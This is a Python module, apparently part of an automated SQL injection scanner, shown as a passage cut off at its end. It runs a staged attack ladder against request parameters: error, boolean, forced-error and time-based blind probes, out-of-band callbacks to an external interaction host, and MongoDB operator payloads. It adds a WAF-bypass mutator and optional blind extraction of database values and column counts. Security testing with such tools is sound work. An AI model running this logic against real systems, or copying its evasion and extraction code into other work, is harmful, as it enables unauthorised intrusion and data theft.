"""Phase 2 — the per-point injection ladder.

Stage 0 baseline -> Stage 1 error-based context break (+ break-and-repair)
-> Stage 2 boolean differential (+ DBMS fingerprint) -> Stage 3 forced-error
oracle -> Stage 4 time-based blind (+ repeat confirm) -> Stage 5 OOB confirm.
WAF-blocked payloads go through the bypass mutator; an unresolved block is
recorded for manual review.
"""
from __future__ import annotations

import hashlib
import json
import re
import statistics
from dataclasses import dataclass, field
from pathlib import Path

from . import dbms as dbmsp
from . import extract as extract_mod
from .hints import build_hints
from .models import Point, RequestContext, Template
from .render import render_template
from .transport import HttpRequest, HttpResponse
from .waf import classify_block, waf_bypass_variants


class _ChallengeStop(Exception):
    """A challenge page was seen — stop this point's ladder (state CHALLENGE)."""

    def __init__(self, payload: str):
        super().__init__(payload)
        self.payload = payload


class _TransportError(Exception):
    """Network/transport failure during a ladder request — point becomes ERROR."""


def _body_hash(body: str) -> str:
    return hashlib.sha1(body.encode("utf-8", "replace")).hexdigest()


def responses_equal(a: HttpResponse, b: HttpResponse) -> bool:
    return a.status == b.status and _body_hash(a.body) == _body_hash(b.body)


@dataclass
class Attempt:
    stage: str
    payload: str
    status: int | None
    length: int
    elapsed: float
    blocked: str | None = None
    note: str = ""


@dataclass
class Baseline:
    status: int | None
    length: int
    body_hash: str
    elapsed_median: float
    elapsed_min: float
    elapsed_max: float
    stable: bool
    error: str | None = None


@dataclass
class PointResult:
    point_id: str
    request_id: str
    position: str
    param_path: str
    state: str                       # CONFIRMED | SUSPECTED | BLOCKED | CHALLENGE | CLEAN | ERROR
    detection: str | None = None     # error_based | boolean | forced_error | time_based | time_based+oob
    dbms: str | None = None
    payload: str | None = None
    evidence: list[str] = field(default_factory=list)
    attempts: list[Attempt] = field(default_factory=list)
    ctx_prefix: str | None = None
    ctx_quote: str | None = None
    blocked: bool = False
    blocked_payload: str | None = None
    waf_blocks: int = 0


@dataclass
class ScanOptions:
    timeout: float = 25.0
    delay: float = 0.0
    rps: float | None = None
    sleep: float = 5.0
    baseline_samples: int = 2
    dbms_hint: str | None = None
    use_oob: bool = True
    oob_wait: float = 20.0
    extract: bool = False
    user_agent: str | None = None
    neg_drift: float = 0.1
    pos_drift: float = 0.5
    max_time: float = 30.0
    skip_statuses: tuple[int, ...] = ()
    transport_retries: int = 1
    waf_variant_budget: int = 16
    max_waf_blocks_per_stage: int = 2


class Scanner:
    def __init__(self, client, options: ScanOptions,
                 contexts: list[RequestContext] | None = None,
                 oob_client=None):
        self.client = client
        self.opt = options
        self.oob = oob_client
        self.contexts_by_id = {c.id: c for c in (contexts or [])}
        hints = build_hints(contexts or [], None, options.dbms_hint)
        self.dbms_order = hints.get("order") or list(dbmsp.DEFAULT_DBMS_ORDER)
        self._context_baselines: dict[str, Baseline] = {}
        self._template_baselines: dict[tuple, Baseline] = {}

    # -- sending -----------------------------------------------------------

    def _with_user_agent(self, headers: list[list[str]]) -> list[list[str]]:
        if not self.opt.user_agent:
            return headers
        out = [list(h) for h in headers]
        for pair in out:
            if pair[0].lower() == "user-agent":
                pair[1] = self.opt.user_agent
                return out
        out.append(["User-Agent", self.opt.user_agent])
        return out

    def _render_request(self, point: Point, payload: str) -> HttpRequest:
        t = render_template(point.template, payload, point.position)
        return HttpRequest(method=t.method, url=t.url,
                           headers=self._with_user_agent(t.headers), body=t.body)

    def _send(self, point: Point, payload: str) -> HttpResponse:
        req = self._render_request(point, payload)
        resp = self.client.send(req)
        tries = 0
        while resp.status is None and tries < max(0, self.opt.transport_retries):
            tries += 1
            resp = self.client.send(req)
        return resp

    def _send_plain(self, point: Point, value: str) -> HttpResponse:
        """Send without WAF classification; transport failure raises."""
        resp = self._send(point, value)
        if resp.status is None:
            raise _TransportError(resp.error or "no response")
        return resp

    # -- baseline ----------------------------------------------------------

    def _measure(self, req: HttpRequest) -> Baseline:
        samples = []
        for _ in range(max(1, self.opt.baseline_samples)):
            s = self.client.send(req)
            tries = 0
            while s.status is None and tries < max(0, self.opt.transport_retries):
                tries += 1
                s = self.client.send(req)
            samples.append(s)
        ok = [s for s in samples if s.status is not None]
        if not ok:
            return Baseline(None, 0, "", 0.0, 0.0, 0.0, False,
                            error=(samples[0].error if samples else "no response"))
        hashes = {_body_hash(s.body) for s in ok}
        statuses = {s.status for s in ok}
        elapsed = [s.elapsed for s in ok]
        return Baseline(
            status=ok[0].status,
            length=len(ok[0].body),
            body_hash=_body_hash(ok[0].body),
            elapsed_median=statistics.median(elapsed),
            elapsed_min=min(elapsed),
            elapsed_max=max(elapsed),
            stable=(len(hashes) == 1 and len(statuses) == 1),
        )

    def _baseline_for(self, point: Point) -> Baseline:
        ctx = self.contexts_by_id.get(point.request_id)
        if ctx is not None:
            if ctx.id not in self._context_baselines:
                req = HttpRequest(ctx.method, ctx.url,
                                  self._with_user_agent(ctx.headers), ctx.body)
                self._context_baselines[ctx.id] = self._measure(req)
            return self._context_baselines[ctx.id]

        benign = point.original_value if point.original_value is not None else "1"
        t = render_template(point.template, benign, point.position)
        req = HttpRequest(t.method, t.url, t.headers, t.body)
        sig = (req.method, req.url, tuple(map(tuple, req.headers)), req.body)
        if sig not in self._template_baselines:
            self._template_baselines[sig] = self._measure(req)
        return self._template_baselines[sig]

    @staticmethod
    def _similar_to_baseline(resp: HttpResponse, baseline: Baseline) -> bool:
        if baseline.status is None or resp.status is None:
            return False
        if resp.status != baseline.status:
            return False
        if baseline.stable:
            return _body_hash(resp.body) == baseline.body_hash
        tol = max(32, int(0.05 * max(baseline.length, 1)))
        return abs(len(resp.body) - baseline.length) <= tol

    # -- numeric arithmetic evaluation (-1 test) ---------------------------

    def _try_arithmetic(self, point: Point, baseline: Baseline,
                        res: PointResult,
                        attempts: list[Attempt]) -> PointResult | None:
        """Quote-free arithmetic oracle (article: `id=1338-1` -> row 1337).

        For digit-only original values: if the backend evaluates the numeric
        expression, `n-1` returns the same response as the literal id `n-1`
        (different from the baseline for `n`, and different from a non-existent
        id control). Confirmed with two offsets.
        """
        raw = (point.original_value or "").strip()
        if not re.fullmatch(r"-?\d+", raw):
            return None
        n = int(raw)
        off = -1 if n >= 2 else 1
        if off == -1:
            pairs = [(f"{n}-1", n - 1), (f"{n}-2", n - 2)]
        else:
            pairs = [(f"{n}+1", n + 1), (f"{n}+2", n + 2)]
        missing = self._send_plain(point, str(n + 1000000))
        hits = 0
        for expr, target in pairs:
            r_a, blk = self._send_with_bypass(point, expr, "arithmetic", attempts)
            if blk:
                self._note_waf(res, expr)
                return None
            r_c = self._send_plain(point, str(target))
            if (responses_equal(r_a, r_c)
                    and not self._similar_to_baseline(r_c, baseline)
                    and not responses_equal(r_c, missing)):
                hits += 1
        if hits >= 2:
            res.state = "CONFIRMED"
            res.detection = "arithmetic"
            res.payload = pairs[0][0]
            res.evidence.append(
                f"numeric arithmetic evaluated: {pairs[0][0]!r} matches id "
                f"{pairs[0][1]} and {pairs[1][0]!r} matches id {pairs[1][1]} "
                f"(baseline differs, missing-id control differs)")
            return res
        return None

    # -- WAF-aware send ----------------------------------------------------

    @staticmethod
    def _bypass_variant_count(attempts: list[Attempt]) -> int:
        return sum(1 for a in attempts if a.note == "bypass_variant")

    def _send_with_bypass(self, point: Point, payload: str, stage: str,
                          attempts: list[Attempt]) -> tuple[HttpResponse | None, str | None]:
        resp = self._send(point, payload)
        if resp.status is None:
            raise _TransportError(resp.error or "no response")
        blk = classify_block(resp)
        attempts.append(Attempt(stage, payload, resp.status, len(resp.body),
                                resp.elapsed, blocked=blk))
        if blk is None:
            return resp, None
        if blk == "challenge":
            raise _ChallengeStop(payload)
        if self._bypass_variant_count(attempts) >= self.opt.waf_variant_budget:
            return None, "waf"
        for variant in waf_bypass_variants(payload):
            if self._bypass_variant_count(attempts) >= self.opt.waf_variant_budget:
                break
            r2 = self._send(point, variant)
            if r2.status is None:
                raise _TransportError(r2.error or "no response")
            b2 = classify_block(r2)
            attempts.append(Attempt(stage + ":bypass", variant, r2.status,
                                    len(r2.body), r2.elapsed, blocked=b2,
                                    note="bypass_variant"))
            if b2 is None:
                return r2, None
            if b2 == "challenge":
                raise _ChallengeStop(variant)
        return None, "waf"

    @staticmethod
    def _blocked_result(res: PointResult, blk: str, payload: str) -> PointResult:
        res.state = "BLOCKED" if blk == "waf" else "CHALLENGE"
        res.payload = payload
        res.evidence.append(
            "WAF block — recorded for manual review" if blk == "waf"
            else "challenge page — stopped")
        return res

    @staticmethod
    def _note_waf(res: PointResult, payload: str) -> None:
        res.blocked = True
        res.waf_blocks += 1
        if res.blocked_payload is None:
            res.blocked_payload = payload

    def _stage_blocked_enough(self, blocks: int) -> bool:
        return blocks >= self.opt.max_waf_blocks_per_stage

    def _note_bypass(self, res: PointResult, attempts: list[Attempt]) -> None:
        for a in reversed(attempts):
            if a.note == "bypass_variant":
                res.evidence.append(f"bypass variant reached the app: {a.payload!r}")
                return

    # -- stage 1 helpers ---------------------------------------------------

    def _confirm_repair(self, point: Point, prefix: str, quote_char: str,
                        baseline: Baseline, res: PointResult,
                        attempts: list[Attempt]) -> bool:
        blocks = 0
        for p in dbmsp.repair_payloads(prefix, quote_char):
            r, blk = self._send_with_bypass(point, p, "repair", attempts)
            if blk:
                self._note_waf(res, p)
                blocks += 1
                if self._stage_blocked_enough(blocks):
                    break
                continue
            if self._similar_to_baseline(r, baseline):
                res.evidence.append(f"repair {p!r} restored the baseline response")
                self._note_bypass(res, attempts)
                return True
        return False

    # -- stage 2 helpers ---------------------------------------------------

    def _fingerprint_dbms(self, point: Point, prefix: str, quote_char: str,
                          true_resp: HttpResponse, false_resp: HttpResponse,
                          res: PointResult, attempts: list[Attempt],
                          op: str = "AND") -> str | None:
        blocks = 0
        for dbms in self.dbms_order:
            pred = dbmsp.BOOLEAN_FINGERPRINTS.get(dbms)
            if not pred:
                continue
            p = dbmsp.boolean_payload(prefix, quote_char, pred, op=op)
            r, blk = self._send_with_bypass(point, p, "dbms_fingerprint", attempts)
            if blk:
                self._note_waf(res, p)
                blocks += 1
                if self._stage_blocked_enough(blocks):
                    break
                continue
            if responses_equal(r, true_resp):
                return dbms
        return None

    def _try_boolean(self, point: Point, contexts: list[tuple[str, str]],
                     baseline: Baseline, res: PointResult,
                     attempts: list[Attempt]) -> PointResult | None:
        blocks = 0
        for prefix, q in contexts:
            op = "AND"
            true_p = dbmsp.boolean_payload(prefix, q, "1=1")
            false_p = dbmsp.boolean_payload(prefix, q, "1=2")
            rt, blk = self._send_with_bypass(point, true_p, "boolean", attempts)
            if blk:
                self._note_waf(res, true_p)
                blocks += 1
                if self._stage_blocked_enough(blocks):
                    return None
                # blocked keyword/syntax — retry the same context with OR
                op = "OR"
                true_p = dbmsp.boolean_payload(prefix, q, "1=1", op=op)
                false_p = dbmsp.boolean_payload(prefix, q, "1=2", op=op)
                rt, blk = self._send_with_bypass(point, true_p, "boolean_alt", attempts)
                if blk:
                    self._note_waf(res, true_p)
                    continue
            rf, blk = self._send_with_bypass(point, false_p, "boolean", attempts)
            if blk:
                self._note_waf(res, false_p)
                blocks += 1
                if self._stage_blocked_enough(blocks):
                    return None
                continue
            if responses_equal(rt, rf):
                continue
            # reproducible?
            rt2, blk = self._send_with_bypass(point, true_p, "boolean_confirm", attempts)
            if blk:
                self._note_waf(res, true_p)
                blocks += 1
                if self._stage_blocked_enough(blocks):
                    return None
                continue
            rf2, blk = self._send_with_bypass(point, false_p, "boolean_confirm", attempts)
            if blk:
                self._note_waf(res, false_p)
                blocks += 1
                if self._stage_blocked_enough(blocks):
                    return None
                continue
            if (responses_equal(rt, rt2) and responses_equal(rf, rf2)
                    and not responses_equal(rt2, rf2)):
                res.state = "CONFIRMED"
                res.detection = "boolean"
                res.payload = true_p
                res.ctx_prefix = prefix
                res.ctx_quote = q
                res.evidence.append(
                    f"boolean oracle reproduced: true[{rt.status}/{len(rt.body)}B] "
                    f"vs false[{rf.status}/{len(rf.body)}B]")
                self._note_bypass(res, attempts)
                res.dbms = self._fingerprint_dbms(point, prefix, q, rt, rf, res,
                                                  attempts, op=op)
                if res.dbms:
                    res.evidence.append(f"boolean fingerprint matched: {res.dbms}")
                return res
        return None

    # -- stage 3 helpers ---------------------------------------------------

    def _try_forced_error(self, point: Point, contexts: list[tuple[str, str]],
                          baseline: Baseline, res: PointResult,
                          attempts: list[Attempt]) -> PointResult | None:
        blocks = 0
        for prefix, q in contexts:
            for dbms in self.dbms_order:
                if dbms not in dbmsp.FORCED_ERROR_TEMPLATES and dbms not in dbmsp.CLOUD_DW:
                    continue
                p1 = dbmsp.forced_error_payload(dbms, prefix, q, "1=1")
                if p1 is None:
                    continue
                r1, blk = self._send_with_bypass(point, p1, "forced_error", attempts)
                if blk:
                    self._note_waf(res, p1)
                    blocks += 1
                    if self._stage_blocked_enough(blocks):
                        return None
                    continue
                if self._similar_to_baseline(r1, baseline):
                    continue
                p2 = dbmsp.forced_error_payload(dbms, prefix, q, "1=2")
                r2, blk = self._send_with_bypass(point, p2, "forced_error_control", attempts)
                if blk:
                    self._note_waf(res, p2)
                    blocks += 1
                    if self._stage_blocked_enough(blocks):
                        return None
                    continue
                if self._similar_to_baseline(r2, baseline):
                    res.state = "CONFIRMED"
                    res.detection = "forced_error"
                    res.dbms = dbms
                    res.payload = p1
                    res.ctx_prefix = prefix
                    res.ctx_quote = q
                    res.evidence.append(
                        f"forced-error oracle: true -> status {r1.status}/{len(r1.body)}B; "
                        f"false -> status {r2.status}/{len(r2.body)}B")
                    self._note_bypass(res, attempts)
                    return res
        return None

    # -- stage 4/5 helpers -------------------------------------------------

    def _is_delayed(self, resp: HttpResponse | None, baseline: Baseline) -> bool:
        """sqltimer-style drift window around sleep multiples (1x..10x)."""
        if resp is None or resp.status is None or baseline.status is None:
            return False
        delta = resp.elapsed - baseline.elapsed_median
        if delta <= 0:
            return False
        if self.opt.max_time is not None and delta > self.opt.max_time:
            return False
        for i in range(1, 11):
            expected = self.opt.sleep * i
            if (expected - self.opt.neg_drift) <= delta <= (expected + self.opt.pos_drift):
                return True
        return False

    def _oob_confirm(self, point: Point, dbms: str, base_val: str, q: str,
                     res: PointResult, attempts: list[Attempt]) -> bool:
        if not self.opt.use_oob or self.oob is None:
            return False
        try:
            inst = self.oob.create_instance()
        except Exception as exc:
            res.evidence.append(f"oob instance failed: {exc}")
            return False
        payload = dbmsp.oob_payload(dbms, base_val, q, inst.hostname)
        if not payload:
            return False
        _, blk = self._send_with_bypass(point, payload, "oob", attempts)
        if blk:
            self._note_waf(res, payload)
            res.evidence.append(f"OOB payload blocked ({blk})")
            return False
        logs = self.oob.wait_for_hit(inst.id, timeout=self.opt.oob_wait)
        if logs:
            hit = logs[0]
            res.evidence.append(
                f"OOB hit on {inst.hostname}: {hit.get('type')} from {hit.get('address')}")
            return True
        res.evidence.append(
            f"no OOB callback on {inst.hostname} within {self.opt.oob_wait}s")
        return False

    def _try_time(self, point: Point, contexts: list[tuple[str, str]],
                  baseline: Baseline, res: PointResult,
                  attempts: list[Attempt], is_identifier: bool = False
                  ) -> PointResult | None:
        if is_identifier:
            blocks = 0
            for dbms in self.dbms_order:
                p = dbmsp.identifier_time_payload(dbms, int(self.opt.sleep))
                if not p:
                    continue
                r, blk = self._send_with_bypass(point, p, "time_based_identifier", attempts)
                if blk:
                    self._note_waf(res, p)
                    blocks += 1
                    if self._stage_blocked_enough(blocks):
                        break
                    continue
                if not self._is_delayed(r, baseline):
                    continue
                r2, blk2 = self._send_with_bypass(point, p, "time_based_identifier_confirm",
                                                  attempts)
                if blk2:
                    self._note_waf(res, p)
                    blocks += 1
                    if self._stage_blocked_enough(blocks):
                        break
                    continue
                if not self._is_delayed(r2, baseline):
                    continue
                res.state = "CONFIRMED"
                res.detection = "time_based"
                res.dbms = dbms
                res.payload = p
                res.evidence.append(
                    f"identifier time-based delay: baseline median "
                    f"{baseline.elapsed_median:.2f}s -> {r.elapsed:.2f}s / {r2.elapsed:.2f}s")
                self._note_bypass(res, attempts)
                return res
            return None

        blocks = 0
        alt_budget = max(0, min(self.opt.waf_variant_budget, 8))
        for prefix, q in contexts:
            for dbms in self.dbms_order:
                secs = int(self.opt.sleep)
                cands = dbmsp.time_payloads(dbms, prefix, q, secs)
                if not cands:
                    continue
                p = cands[0]
                r, blk = self._send_with_bypass(point, p, "time_based", attempts)
                if blk:
                    self._note_waf(res, p)
                    blocks += 1
                    if self._stage_blocked_enough(blocks):
                        return None
                    # primary payload blocked → try alternate syntax + OR form
                    alt_hit = None
                    alt_first = None
                    alt_confirm = None
                    alts = cands[1:] + dbmsp.time_payloads(dbms, prefix, q, secs, op="OR")
                    for alt in alts:
                        if alt_budget <= 0:
                            break
                        alt_budget -= 1
                        ra, blka = self._send_with_bypass(point, alt, "time_based_alt",
                                                          attempts)
                        if blka:
                            self._note_waf(res, alt)
                            continue
                        if not self._is_delayed(ra, baseline):
                            continue
                        rc, blkc = self._send_with_bypass(point, alt,
                                                          "time_based_alt_confirm", attempts)
                        if blkc:
                            self._note_waf(res, alt)
                            continue
                        if self._is_delayed(rc, baseline):
                            alt_hit, alt_first, alt_confirm = alt, ra, rc
                            break
                    if alt_hit is not None:
                        res.state = "CONFIRMED"
                        res.detection = "time_based"
                        res.dbms = dbms
                        res.payload = alt_hit
                        res.ctx_prefix = prefix
                        res.ctx_quote = q
                        res.evidence.append(
                            f"time-based delay (alternate payload): baseline median "
                            f"{baseline.elapsed_median:.2f}s -> "
                            f"{alt_first.elapsed:.2f}s / {alt_confirm.elapsed:.2f}s")
                        self._note_bypass(res, attempts)
                        if self._oob_confirm(point, dbms, prefix, q, res, attempts):
                            res.detection = "time_based+oob"
                        return res
                    continue
                if not self._is_delayed(r, baseline):
                    continue
                r2, blk2 = self._send_with_bypass(point, p, "time_based_confirm", attempts)
                if blk2:
                    self._note_waf(res, p)
                    blocks += 1
                    if self._stage_blocked_enough(blocks):
                        return None
                    continue
                if not self._is_delayed(r2, baseline):
                    continue
                res.state = "CONFIRMED"
                res.detection = "time_based"
                res.dbms = dbms
                res.payload = p
                res.ctx_prefix = prefix
                res.ctx_quote = q
                res.evidence.append(
                    f"time-based delay: baseline median {baseline.elapsed_median:.2f}s -> "
                    f"{r.elapsed:.2f}s / {r2.elapsed:.2f}s")
                self._note_bypass(res, attempts)
                if self._oob_confirm(point, dbms, prefix, q, res, attempts):
                    res.detection = "time_based+oob"
                return res

        # last resort: MySQL XOR polyglot (all quote contexts in one payload)
        if "mysql" in self.dbms_order:
            p = dbmsp.mysql_xor_polyglot(int(self.opt.sleep))
            r, blk = self._send_with_bypass(point, p, "time_based_polyglot", attempts)
            if blk:
                self._note_waf(res, p)
            elif self._is_delayed(r, baseline):
                r2, blk2 = self._send_with_bypass(point, p, "time_based_polyglot_confirm",
                                                  attempts)
                if blk2:
                    self._note_waf(res, p)
                elif self._is_delayed(r2, baseline):
                    res.state = "CONFIRMED"
                    res.detection = "time_based"
                    res.dbms = "mysql"
                    res.payload = p
                    res.evidence.append(
                        f"XOR polyglot time delay: {r.elapsed:.2f}s / {r2.elapsed:.2f}s "
                        f"(baseline {baseline.elapsed_median:.2f}s)")
                    return res
        return None

    # -- NoSQL (MongoDB) ---------------------------------------------------

    def _try_nosql(self, point: Point, baseline: Baseline, res: PointResult,
                   attempts: list[Attempt]) -> PointResult | None:
        if point.position not in ("json_value",):
            return None
        blocks = 0
        for payload in dbmsp.MONGODB_JSON_PAYLOADS:
            r, blk = self._send_with_bypass(point, payload, "nosql", attempts)
            if blk:
                self._note_waf(res, payload)
                blocks += 1
                if self._stage_blocked_enough(blocks):
                    break
                continue
            if self._similar_to_baseline(r, baseline):
                continue
            r2, blk2 = self._send_with_bypass(point, payload, "nosql_confirm", attempts)
            if blk2:
                self._note_waf(res, payload)
                blocks += 1
                if self._stage_blocked_enough(blocks):
                    break
                continue
            if not self._similar_to_baseline(r2, baseline) and responses_equal(r, r2):
                res.state = "SUSPECTED"
                res.detection = "nosql"
                res.dbms = "mongodb"
                res.payload = payload
                res.evidence.append(
                    f"NoSQL operator payload changed the response reproducibly: "
                    f"{payload} -> status {r.status}/{len(r.body)}B")
                return res
        return None

    # -- format-gate / identifier / extraction helpers ---------------------

    @staticmethod
    def _is_error_like(resp: HttpResponse | None) -> bool:
        if resp is None or resp.status is None:
            return True
        if resp.status >= 500:
            return True
        return bool(dbmsp.match_error_signatures(resp.body))

    def _format_gate_check(self, point: Point, quote_char: str,
                           attempts: list[Attempt], res: PointResult) -> bool:
        """Doubled-quote + SQL-inert control battery (skill: format-gate check)."""
        doubled = "zz" + quote_char + quote_char + "zz"
        resps = []
        for p in (doubled, "%", "\\"):
            r, blk = self._send_with_bypass(point, p, "format_gate_control", attempts)
            if blk is not None:
                self._note_waf(res, p)
                return False
            resps.append(r)
        if not all(self._is_error_like(r) for r in resps):
            return False
        ident = {(r.status, _body_hash(r.body)) for r in resps}
        if len(ident) == 1:
            return True
        sigs = [tuple(dbmsp.match_error_signatures(r.body)) for r in resps]
        return bool(sigs[0]) and all(s == sigs[0] for s in sigs)

    def _identifier_cast_probe(self, point: Point, attempts: list[Attempt],
                               res: PointResult) -> bool:
        rb, blk = self._send_with_bypass(point, dbmsp.IDENTIFIER_BOGUS,
                                         "identifier_bogus", attempts)
        if blk is not None:
            self._note_waf(res, dbmsp.IDENTIFIER_BOGUS)
            return False
        blocks = 0
        for p in dbmsp.IDENTIFIER_CAST_PROBES:
            r, blk = self._send_with_bypass(point, p, "identifier_cast", attempts)
            if blk is not None:
                self._note_waf(res, p)
                blocks += 1
                if self._stage_blocked_enough(blocks):
                    break
                continue
            sig = dbmsp.match_error_signatures(r.body)
            differs = (r.status != rb.status) or (_body_hash(r.body) != _body_hash(rb.body))
            if sig or (differs and (r.status or 0) >= 400):
                res.evidence.append(
                    f"identifier cast oracle signal: {p!r} -> status {r.status} "
                    f"({len(r.body)}B) vs bogus status {rb.status}")
                return True
        return False

    def _context_candidates(self, point: Point, res: PointResult):
        if res.ctx_prefix is not None:
            return [(res.ctx_prefix, res.ctx_quote or "")]
        return dbmsp.condition_contexts(point.original_value or "")

    def _maybe_extract(self, point: Point, res: PointResult) -> None:
        if res.dbms == "mysql":
            self._extract_mysql_extractvalue(point, res)
        if (res.detection or "").startswith("error_based") and res.ctx_prefix is not None:
            self._extract_order_by_columns(point, res)
        if res.detection in ("boolean", "time_based", "time_based+oob") \
                and res.ctx_prefix is not None:
            self._extract_blind(point, res)

    def _extract_mysql_extractvalue(self, point: Point, res: PointResult) -> None:
        for prefix, q in self._context_candidates(point, res):
            found = False
            for label, query in extract_mod.MYSQL_EXTRACT_QUERIES:
                payload = extract_mod.extractvalue_payload(prefix, q, query)
                r, blk = self._send_with_bypass(point, payload, "extract", res.attempts)
                if blk is not None:
                    continue
                val = extract_mod.parse_extractvalue(r.body)
                if val:
                    res.evidence.append(f"extracted {label} = {val!r}")
                    found = True
            if found:
                return

    def _extract_order_by_columns(self, point: Point, res: PointResult) -> None:
        prefix = res.ctx_prefix or ""
        q = res.ctx_quote or ""
        for n in range(1, 26):
            payload = f"{prefix}{q} ORDER BY {n}-- -"
            r, blk = self._send_with_bypass(point, payload, "extract_order_by",
                                            res.attempts)
            if blk is not None:
                continue
            if self._is_error_like(r):
                res.evidence.append(f"UNION column count via ORDER BY: {n - 1}")
                return

    def _extract_blind(self, point: Point, res: PointResult) -> None:
        dbms = res.dbms or ""
        if dbms not in dbmsp.RELATIONAL:
            return
        expr = dbmsp.BLIND_DB_EXPR.get(dbms)
        if not expr:
            return
        prefix = res.ctx_prefix or ""
        q = res.ctx_quote or ""
        baseline = self._baseline_for(point)

        if res.detection == "boolean":
            tp = dbmsp.boolean_payload(prefix, q, "1=1")
            fp = dbmsp.boolean_payload(prefix, q, "1=2")
            rt, blk = self._send_with_bypass(point, tp, "extract_blind_ref", res.attempts)
            if blk is not None:
                return
            rf, blk = self._send_with_bypass(point, fp, "extract_blind_ref", res.attempts)
            if blk is not None:
                return
            if responses_equal(rt, rf):
                return

            def oracle(cond: str):
                p = dbmsp.boolean_payload(prefix, q, cond)
                r2, blk2 = self._send_with_bypass(point, p, "extract_blind", res.attempts)
                if blk2 is not None:
                    return None
                return responses_equal(r2, rt)
        else:
            def oracle(cond: str):
                p = dbmsp.time_cond_payload(dbms, prefix, q, cond, int(self.opt.sleep))
                if not p:
                    return None
                r2, blk2 = self._send_with_bypass(point, p, "extract_blind_time",
                                                  res.attempts)
                if blk2 is not None:
                    return None
                return self._is_delayed(r2, baseline)

        def bsearch_gt(expr_str: str, lo: int, hi: int):
            while lo < hi:
                mid = (lo + hi) // 2
                got = oracle(f"{expr_str} > {mid}")
                if got is None:
                    return None
                if got:
                    lo = mid + 1
                else:
                    hi = mid
            return lo

        length = bsearch_gt(dbmsp.blind_len_expr(dbms, expr), 0, 64)
        if length is None or length <= 0:
            return
        max_len = min(length, 32 if res.detection == "boolean" else 12)
        chars = []
        for pos in range(1, max_len + 1):
            code = bsearch_gt(dbmsp.blind_char_expr(dbms, expr, pos), 32, 126)
            if code is None:
                break
            chars.append(chr(code))
        val = "".join(chars)
        if val:
            res.evidence.append(
                f"blind extracted {dbms} database expression = {val!r} (length {length})")

    # -- top-level ---------------------------------------------------------

    def scan_point(self, point: Point) -> PointResult:
        res = self._scan_point(point)
        if res.state == "CONFIRMED" and self.opt.extract:
            try:
                self._maybe_extract(point, res)
            except (_ChallengeStop, _TransportError) as exc:
                res.evidence.append(f"extraction stopped: {exc}")
        return res

    def _scan_point(self, point: Point) -> PointResult:
        attempts: list[Attempt] = []
        res = PointResult(point.id, point.request_id, point.position,
                          point.param_path, state="CLEAN")
        res.attempts = attempts
        try:
            return self._scan_point_body(point, res, attempts)
        except _ChallengeStop as exc:
            return self._blocked_result(res, "challenge", exc.payload)
        except _TransportError as exc:
            res.state = "ERROR"
            res.evidence.append(f"transport error: {exc}")
            return res

    def _scan_point_body(self, point: Point, res: PointResult,
                         attempts: list[Attempt]) -> PointResult:
        baseline = self._baseline_for(point)
        if baseline.status is None:
            res.state = "ERROR"
            res.evidence.append(f"baseline request failed: {baseline.error}")
            return res
        if self.opt.skip_statuses and baseline.status in self.opt.skip_statuses:
            res.state = "SKIPPED"
            res.evidence.append(
                f"baseline status {baseline.status} — dead endpoint skipped")
            return res

        # Stage 0.5 — quote-free numeric arithmetic evaluation (-1 test)
        arith = self._try_arithmetic(point, baseline, res, attempts)
        if arith is not None:
            return arith

        base_val = point.original_value or ""
        is_identifier = "identifier_param" in (point.tags or [])
        contexts = dbmsp.condition_contexts(base_val)

        identifier_signal = False
        if is_identifier:
            identifier_signal = self._identifier_cast_probe(point, attempts, res)

        # Stage 1 — error-based context break
        error_matches: list[str] = []
        error_blocks = 0
        for prefix, q in contexts:
            if q == "":
                continue
            probe = prefix + q
            resp, blk = self._send_with_bypass(point, probe, "error_probe", attempts)
            if blk:
                self._note_waf(res, probe)
                error_blocks += 1
                if self._stage_blocked_enough(error_blocks):
                    break
                continue
            matches = dbmsp.match_error_signatures(resp.body)
            if matches:
                error_matches = matches
                res.payload = probe
                res.evidence.append(
                    f"error signature {matches[0]} on probe {probe!r} "
                    f"(status {resp.status}, {len(resp.body)}B)")
                if self._format_gate_check(point, q, attempts, res):
                    res.state = "FORMAT_GATE"
                    res.evidence.append(
                        "format gate: doubled-quote, %, and \\ controls error identically")
                    return res
                confirmed = self._confirm_repair(
                    point, prefix, q, baseline, res, attempts)
                if confirmed:
                    res.state = "CONFIRMED"
                    res.detection = "error_based"
                    res.dbms = matches[0]
                    res.ctx_prefix = prefix
                    res.ctx_quote = q
                    self._note_bypass(res, attempts)
                    return res
                res.evidence.append("error signal not confirmed by repair")
                break

        # Stage 2 — boolean differential
        out = self._try_boolean(point, contexts, baseline, res, attempts)
        if out is not None:
            return out

        # Stage 3 — forced-error oracle
        out = self._try_forced_error(point, contexts, baseline, res, attempts)
        if out is not None:
            return out

        # Stage 4 — time-based blind (plus stage 5 OOB confirm)
        out = self._try_time(point, contexts, baseline, res, attempts,
                             is_identifier=is_identifier)
        if out is not None:
            return out

        # NoSQL / MongoDB operator payloads (JSON values only)
        out = self._try_nosql(point, baseline, res, attempts)
        if out is not None:
            return out

        if error_matches:
            res.state = "SUSPECTED"
            res.detection = "error_based_unconfirmed"
            res.dbms = error_matches[0]
            return res

        if identifier_signal:
            res.state = "SUSPECTED"
            res.detection = "identifier_cast_oracle"
            return res

        if res.blocked:
            return self._blocked_result(res, "waf", res.blocked_payload or "")

        return res


# ---------------------------------------------------------------------------
# JSONL loaders
# ---------------------------------------------------------------------------

def point_from_dict(d: dict) -> Point:
    t = d["template"]
    template = Template(method=t["method"], url=t["url"],
                        headers=t.get("headers", []), body=t.get("body"))
    return Point(
        id=d["id"], request_id=d["request_id"], origin=d["origin"],
        position=d["position"], param_path=d["param_path"],
        original_value=d.get("original_value"), tags=d.get("tags", []),
        synthetic=d.get("synthetic", False), template=template,
    )


def load_points(path: str | Path) -> list[Point]:
    out: list[Point] = []
    with open(path, encoding="utf-8") as fh:
        for line in fh:
            line = line.strip()
            if line:
                out.append(point_from_dict(json.loads(line)))
    return out


def load_contexts(path: str | Path) -> list[RequestContext]:
    out: list[RequestContext] = []
    with open(path, encoding="utf-8") as fh:
        for line in fh:
            line = line.strip()
            if line:
                d = json.loads(line)
                out.append(RequestContext(**d))
    return out


def result_from_dict(d: dict) -> PointResult:
    attempts = [
        Attempt(stage=a.get("stage", ""), payload=a.get("payload", ""),
                status=a.get("status"), length=a.get("length", 0),
                elapsed=a.get("elapsed", 0.0), blocked=a.get("blocked"),
                note=a.get("note", ""))
        for a in (d.get("attempts") or [])
    ]
    return PointResult(
        point_id=d["point_id"],
        request_id=d.get("request_id", ""),
        position=d.get("position", ""),
        param_path=d.get("param_path", ""),
